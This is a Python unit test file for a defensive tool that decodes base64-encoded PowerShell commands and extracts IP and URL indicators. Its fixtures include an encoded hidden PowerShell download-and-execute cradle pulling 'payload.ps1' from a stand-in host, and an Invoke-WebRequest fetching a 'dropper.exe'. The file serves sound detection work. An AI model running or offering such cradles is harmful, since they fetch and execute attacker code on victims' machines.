import unittest
from decoder import decode_powershell_b64, extract_iocs


class TestDecoder(unittest.TestCase):
    def test_decode_valid_utf16le_powershell(self):
        cmd = (
            "powershell.exe -NoP -W Hidden -enc "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgA1ADAALwBwAGEAeQBsAG8AYQBkAC4AcABzADEAJwApAA=="
        )
        result = decode_powershell_b64(cmd)
        self.assertTrue(result["detected"])
        self.assertEqual(
            result["decoded"],
            "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.50/payload.ps1')",
        )

    def test_decode_unpadded_base64(self):
        # Строка без завершающих '=='
        cmd = (
            "powershell.exe -EncodedCommand "
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgA1ADAALwBwAGEAeQBsAG8AYQBkAC4AcABzADEAJwApAA"
        )
        result = decode_powershell_b64(cmd)
        self.assertTrue(result["detected"])
        self.assertIn("DownloadString", str(result["decoded"]))

    def test_plain_command_not_detected_as_encoded(self):
        result = decode_powershell_b64("whoami /all")
        self.assertFalse(result["detected"])
        self.assertEqual(result["decoded"], "")

    def test_extract_iocs(self):
        text = "Invoke-WebRequest http://10.0.0.5:8080/dropper.exe -OutFile C:\\Temp\\a.exe"
        iocs = extract_iocs(text)
        self.assertEqual(iocs["ips"], ["10.0.0.5"])
        self.assertEqual(iocs["urls"], ["http://10.0.0.5:8080/dropper.exe"])


if __name__ == "__main__":
    unittest.main()
